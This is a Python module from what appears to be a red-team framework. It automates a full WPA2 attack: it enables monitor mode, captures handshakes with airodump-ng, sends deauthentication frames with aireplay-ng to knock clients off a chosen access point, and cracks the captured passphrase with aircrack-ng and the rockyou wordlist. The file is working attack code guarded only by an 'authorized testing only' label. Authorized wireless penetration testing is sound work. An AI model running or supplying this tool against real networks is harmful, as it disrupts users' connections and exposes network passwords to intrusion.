"""
RedTeam Framework - Module: wireless/wpa2_capture
WPA2 handshake capture using aircrack-ng suite.
NOTE: Requires a wireless adapter that supports monitor mode.
FOR AUTHORIZED TESTING ONLY.
"""

from __future__ import annotations

import asyncio
import os
from typing import Any, Dict, List

from framework.modules.base import BaseModule, Finding, ModuleResult, Severity


class WPA2CaptureModule(BaseModule):

    def info(self) -> Dict[str, Any]:
        return {
            "name": "wpa2_capture",
            "description": (
                "Capture WPA2 4-way handshakes using aircrack-ng suite. "
                "Optionally sends deauth frames to force re-association. "
                "FOR AUTHORIZED TESTING ONLY."
            ),
            "author": "RTF Core Team",
            "category": "wireless",
            "version": "1.0",
            "references": [
                "https://www.aircrack-ng.org",
                "https://github.com/derv82/wifite2",
            ],
            "tags": ["wireless", "wpa2", "handshake"],
        }

    def _declare_options(self) -> None:
        self._register_option("interface", "Wireless interface (e.g. wlan0)", required=True)
        self._register_option("bssid", "Target AP BSSID (MAC address)", required=False, default="")
        self._register_option("essid", "Target SSID name", required=False, default="")
        self._register_option("channel", "Target WiFi channel (1-14)", required=False, default="", )
        self._register_option("capture_file", "Output capture file base name", required=False, default="/tmp/capture")
        self._register_option(
            "deauth_count",
            "Number of deauth frames to send (0 = passive only)",
            required=False,
            default=5,
            type=int,
        )
        self._register_option("capture_duration", "Seconds to capture (0 = until Ctrl-C)", required=False, default=60, type=int)
        self._register_option("crack_after", "Automatically attempt to crack after capture", required=False, default=False, type=bool)
        self._register_option("wordlist", "Wordlist for cracking (if crack_after=True)", required=False, default="/usr/share/wordlists/rockyou.txt")

    async def run(self) -> ModuleResult:
        interface: str = self.get("interface")
        bssid: str = self.get("bssid")
        essid: str = self.get("essid")
        channel: str = self.get("channel")
        capture_file: str = self.get("capture_file")
        deauth_count: int = self.get("deauth_count")
        capture_duration: int = self.get("capture_duration")
        crack_after: bool = self.get("crack_after")
        wordlist: str = self.get("wordlist")

        self.require_tool("airmon-ng")
        self.require_tool("airodump-ng")

        # Put interface into monitor mode
        self.log.info(f"Enabling monitor mode on {interface}")
        await self.run_command_async(["airmon-ng", "start", interface], timeout=15)
        mon_iface = f"{interface}mon"

        # Build airodump command
        dump_cmd = [
            "airodump-ng",
            "--write", capture_file,
            "--output-format", "pcap",
        ]
        if bssid:
            dump_cmd += ["--bssid", bssid]
        if essid:
            dump_cmd += ["--essid", essid]
        if channel:
            dump_cmd += ["--channel", channel]
        dump_cmd.append(mon_iface)

        self.log.info(f"Starting capture on {mon_iface} — duration: {capture_duration}s")

        # Start airodump asynchronously
        proc = await asyncio.create_subprocess_exec(
            *dump_cmd,
            stdout=asyncio.subprocess.DEVNULL,
            stderr=asyncio.subprocess.DEVNULL,
        )

        try:
            if deauth_count > 0 and bssid:
                # Wait a few seconds then send deauths
                await asyncio.sleep(5)
                self.require_tool("aireplay-ng")
                deauth_cmd = [
                    "aireplay-ng",
                    "--deauth", str(deauth_count),
                    "-a", bssid,
                    mon_iface,
                ]
                self.log.info(f"Sending {deauth_count} deauth frames to {bssid}")
                await self.run_command_async(deauth_cmd, timeout=30)

            if capture_duration > 0:
                await asyncio.sleep(capture_duration)
                proc.terminate()
            else:
                await proc.wait()
        finally:
            try:
                proc.terminate()
            except Exception:
                pass
            # Restore interface
            await self.run_command_async(["airmon-ng", "stop", mon_iface], timeout=15)

        # Find captured files
        cap_files = []
        for ext in (".cap", "-01.cap"):
            f = capture_file + ext
            if os.path.exists(f):
                cap_files.append(f)

        if not cap_files:
            # airodump names files with -01.cap, -02.cap etc.
            import glob
            cap_files = glob.glob(f"{capture_file}-*.cap")

        findings: List[Finding] = []
        crack_result = None

        if cap_files:
            findings.append(
                self.make_finding(
                    title=f"WPA2 capture file(s) saved: {cap_files}",
                    target=bssid or essid or interface,
                    severity=Severity.HIGH,
                    description="WPA2 handshake or PMKID capture file(s) obtained.",
                    evidence={"files": cap_files, "bssid": bssid, "essid": essid},
                    tags=["wireless", "wpa2", "handshake"],
                )
            )

            # Optional cracking
            if crack_after and os.path.exists(wordlist):
                self.log.info("Starting offline cracking with aircrack-ng")
                for cap in cap_files:
                    crack_stdout, _, crack_rc = await self.run_command_async(
                        ["aircrack-ng", cap, "-w", wordlist, "-q"],
                        timeout=3600,
                    )
                    if "KEY FOUND" in crack_stdout:
                        import re
                        m = re.search(r"KEY FOUND! \[ (.+?) \]", crack_stdout)
                        if m:
                            key = m.group(1)
                            findings.append(
                                self.make_finding(
                                    title=f"WPA2 Key cracked: {key}",
                                    target=bssid or essid,
                                    severity=Severity.CRITICAL,
                                    description=f"WPA2 passphrase discovered: {key}",
                                    evidence={"key": key, "cap_file": cap},
                                    tags=["wireless", "password-cracking", "critical"],
                                )
                            )
                            crack_result = key

        return ModuleResult(
            success=bool(cap_files),
            output={
                "interface": interface,
                "capture_files": cap_files,
                "cracked_key": crack_result,
            },
            findings=findings,
        )
